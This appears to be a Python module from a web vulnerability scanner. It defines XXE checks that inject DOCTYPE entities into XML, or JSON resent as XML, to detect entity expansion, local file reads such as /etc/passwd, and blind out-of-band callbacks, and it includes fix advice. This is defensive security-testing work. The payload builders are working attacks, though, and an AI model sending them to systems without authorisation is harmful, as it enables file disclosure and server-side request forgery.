"""XML external entities, for requests that carry XML (or whose JSON endpoint also takes XML).

``xxe.internal_entity``  the parser expands entities declared in our DOCTYPE (two flat entities, low)
``xxe.external_file``    an external entity returns ``/etc/passwd`` or ``win.ini`` (marker line only)
``xxe.oob``              blind: the parser fetches a URL on the out-of-band server

The XML document is taken from the request body, from a parameter whose value is XML, or is built
from a JSON body (sent as ``application/xml``). Bodies normally mean POST, so those requests need
``state_changing``. Entities are never nested, repeated or recursive: nothing here can amplify.
Nothing is parsed with an XML library on our side.

Worst case requests per request with XML, baseline excluded (+1 for a JSON endpoint):
``xxe.internal_entity`` 7, ``xxe.external_file`` 10, ``xxe.oob`` 3.
"""
from __future__ import annotations

import json
import re
from dataclasses import dataclass
from typing import Callable, Optional
from xml.sax.saxutils import escape

from ..http import Req
from ..model import Check, CheckInfo, insertion_points
from ..registry import register
from .lfi import MARKERS, prove, rnd

MAX_DOC = 100_000
MAX_LOCATE = 5          # requests spent on finding an element that comes back
MAX_LEAVES = 10         # elements changed at once

_NAME = r"[A-Za-z_][\w.:-]{0,100}"
_PROLOG = re.compile(r"\s*(?:<\?.*?\?>\s*|<!--.*?-->\s*)*", re.S)
_DOCTYPE = re.compile(r"<!DOCTYPE[^\[>]*(?:\[[^\]]*\]\s*)?>\s*", re.I)
_ROOT = re.compile(rf"<({_NAME})[\s/>]")
_LEAF = re.compile(rf"<({_NAME})(?:\s[^<>]*)?>([^<>]*)</\1\s*>")
_CREDENTIAL = re.compile(r"pass|token|signature|digest|nonce|secret|username", re.I)
_REFUSED = re.compile(r"(?:DOCTYPE|DTD|entit(?:y|ies))[^\r\n]{0,60}(?:prohibited|disallow|not allowed|forbidden|not supported)",
                      re.I)


@dataclass(frozen=True)
class Carrier:
    """An XML document and how to send another one in its place."""

    doc: str
    build: Callable[[str], Req]
    point: object = None


def split_document(doc: str) -> Optional[tuple]:
    """(prolog, root element name, rest) without any DOCTYPE, or None when this is not XML."""
    if len(doc) > MAX_DOC or doc.lstrip("\ufeff \t\r\n")[:1] != "<":
        return None
    doc = doc.lstrip("\ufeff \t\r\n")
    at = _PROLOG.match(doc).end()
    prolog, rest = doc[:at], _DOCTYPE.sub("", doc[at:], count=1)
    root = _ROOT.match(rest)
    return None if not root or root.group(1).lower() == "html" else (prolog, root.group(1), rest)


def with_dtd(doc: str, subset: str, fill=None, external: str = "") -> str:
    """``doc`` with our DOCTYPE; ``fill`` maps leaf element numbers to new (raw) content."""
    prolog, root, rest = split_document(doc)
    n = iter(range(len(rest)))

    def put(m):
        i = next(n)
        return m.group(0) if not fill or i not in fill else \
            m.group(0)[:m.start(2) - m.start()] + fill[i] + m.group(0)[m.end(2) - m.start():]
    system = f' SYSTEM "{external}"' if external else ""
    return f"{prolog}<!DOCTYPE {root}{system} [{subset}]>{_LEAF.sub(put, rest)}"


def leaf_sets(doc: str, shown: str) -> list:
    """Groups of leaf elements to try, those whose text is visible in the baseline page first."""
    leaves = [(i, m.group(2).strip()) for i, m in enumerate(_LEAF.finditer(split_document(doc)[2]))
              if not _CREDENTIAL.search(m.group(1))]
    visible = [i for i, text in leaves if len(text) > 2 and text in shown][:2]
    sets = [(i,) for i in visible] + [tuple(i for i, _ in leaves[:MAX_LEAVES])] + [(i,) for i, _ in leaves]
    return [s for s in dict.fromkeys(sets) if s][:MAX_LOCATE]


def json_to_xml(text: str) -> str:
    """A JSON object as ``<root>`` with one element per key; '' when that is not possible."""
    def node(name, value, depth):
        if not re.fullmatch(r"[A-Za-z_][\w.-]{0,100}", name) or depth > 8:
            return ""
        if isinstance(value, list):
            return "".join(node(name, v, depth + 1) for v in value[:20])
        if isinstance(value, dict):
            inner = "".join(node(k, v, depth + 1) for k, v in value.items())
        else:
            inner = escape(value if isinstance(value, str) else "" if value is None else json.dumps(value))
        return f"<{name}>{inner}</{name}>"
    try:
        data = json.loads(text) if len(text) <= MAX_DOC else None
        return node("root", data, 0) if isinstance(data, dict) and data else ""
    except (ValueError, RecursionError):
        return ""


def carrier(ctx, req: Req, baseline) -> Optional[Carrier]:
    """Where ``req`` takes XML, or None. Costs one request, and only for a JSON body."""
    if req.state_changing and not ctx.allows_risk("state_changing"):
        return None
    if req.body and split_document(req.body):
        return Carrier(req.body, lambda d: req.with_(body=d))
    if req.body.lstrip()[:1] == "{":
        doc = json_to_xml(req.body)
        as_xml = req.with_header("Content-Type", "application/xml")
        if doc:
            plain = ctx.send(as_xml.with_(body=doc))
            if plain.ok and plain.status == baseline.status:
                return Carrier(doc, lambda d: as_xml.with_(body=d))
    for point in insertion_points(req):
        if point.kind in ("query", "form", "json", "cookie") and split_document(point.value):
            return Carrier(point.value, point.build, point)
    return None


def expansion_probe(car: Carrier, leaves: tuple) -> tuple:
    """(request, expected text). The middle part sits in the element, the outer parts only in the
    DTD, so no echo of the document (even with its markup removed) holds the expected text."""
    a, mid, b = rnd(), rnd(), rnd()
    subset = f'<!ENTITY rva "{a}"><!ENTITY rvb "{b}">'
    return car.build(with_dtd(car.doc, subset, dict.fromkeys(leaves, f"&rva;{mid}&rvb;"))), a + mid + b


def locate(ctx, car: Carrier, baseline) -> Optional[tuple]:
    """(leaves, request, response) of the first elements whose expanded content comes back."""
    for leaves in leaf_sets(car.doc, baseline.body):
        req, expected = expansion_probe(car, leaves)
        resp = ctx.send(req)
        if resp.ok and expected in resp.body:
            return leaves, req, resp
        if _REFUSED.search(resp.body[:20_000]):
            return None
    return None


_FIX = ("Turn off DTDs in the XML parser (disallow-doctype-decl), or at least external general and parameter entities "
        "and external DTD loading.")
_REFS = ("https://cheatsheetseries.owasp.org/cheatsheets/XML_External_Entity_Prevention_Cheat_Sheet.html",
         "https://portswigger.net/web-security/xxe")


@register
class InternalEntity(Check):
    info = CheckInfo(
        id="xxe.internal_entity", title="XML parser accepts a DOCTYPE and expands its entities", scope="request",
        severity="low", cwe="CWE-776", tags=("injection", "xml"), model="Burp", remediation=_FIX, references=_REFS)

    def run_request(self, ctx, req, baseline):
        car = carrier(ctx, req, baseline)
        hit = car and locate(ctx, car, baseline)
        if not hit:
            return
        leaves, first, resp = hit
        # Control: the same declarations with the references escaped; they must stay text.
        a, mid, b = rnd(), rnd(), rnd()
        control = car.build(with_dtd(car.doc, f'<!ENTITY rva "{a}"><!ENTITY rvb "{b}">',
                                     dict.fromkeys(leaves, f"&amp;rva;{mid}&amp;rvb;")))
        other = ctx.send(control)
        if not other.ok or a + mid + b in other.body:
            return
        again, expected = expansion_probe(car, leaves)
        repeat = ctx.send(again)
        yield self.finding(
            url=req.url, point=car.point, request=first, response=resp, steps=[control],
            confidence="confirmed" if repeat.ok and expected in repeat.body else "firm",
            description="On its own this is a hardening gap; it matters because external entities often work too.",
            evidence="Two entities declared in our DOCTYPE came back as their random values around a random text from "
                     "the element; the same document with escaped references returned no such value.")


@register
class ExternalFile(Check):
    info = CheckInfo(
        id="xxe.external_file", title="XXE: an external entity returns a local file", scope="request", severity="high",
        cwe="CWE-611", tags=("injection", "xml", "file"), model="XXEinjector, Burp", remediation=_FIX, references=_REFS)

    def run_request(self, ctx, req, baseline):
        car = carrier(ctx, req, baseline)
        # A parser that returns external entities returns internal ones: find the element first.
        hit = car and locate(ctx, car, baseline)
        if not hit:
            return
        fill = dict.fromkeys(hit[0], "&rvf;")
        for target, prefix in zip(MARKERS, ("file:///", "file:///c:/")):
            proof = prove(ctx, lambda path, p=prefix: car.build(
                with_dtd(car.doc, f'<!ENTITY rvf SYSTEM "{p}{path}">', fill)), target, baseline.body)
            if proof:
                yield self.finding(url=req.url, point=car.point, **proof)
            if proof is not None:
                return


@register
class OutOfBand(Check):
    info = CheckInfo(
        id="xxe.oob", title="Blind XXE: the XML parser contacts an external server", scope="request", severity="high",
        cwe="CWE-611", tags=("injection", "xml", "oob"), model="XXEinjector, Burp", needs_oob=True, remediation=_FIX,
        references=_REFS + ("https://portswigger.net/web-security/xxe/blind",))

    def run_request(self, ctx, req, baseline):
        """Sends only; the engine turns an interaction with a handle into the finding."""
        car = carrier(ctx, req, baseline) if ctx.oob.enabled else None
        if not car:
            return ()
        groups = leaf_sets(car.doc, baseline.body)
        techniques = [
            ("parameter entity", lambda u: with_dtd(car.doc, f'<!ENTITY % rvp SYSTEM "{u}"> %rvp;')),
            ("external DTD", lambda u: with_dtd(car.doc, "", external=u)),
        ]
        if groups:
            techniques.append(("general entity", lambda u: with_dtd(
                car.doc, f'<!ENTITY rvf SYSTEM "{u}">', {groups[0][0]: "&rvf;"})))
        for label, make in techniques:
            handle = ctx.oob.new(label=f"xxe {label}")
            probe = car.build(make(handle.url))
            handle.finding = self.finding(
                url=req.url, point=car.point, request=probe, confidence="tentative", detail={"technique": label},
                evidence=f"The {label} in the request names the unique host {handle.host}, which was then contacted.",
                description="A DNS lookup alone can also come from a mail or security filter that follows addresses in "
                            "request bodies; an HTTP request from the target's own address is the strong proof.")
            resp = ctx.send(probe)
            if _REFUSED.search(resp.body[:20_000]):
                break
        return ()
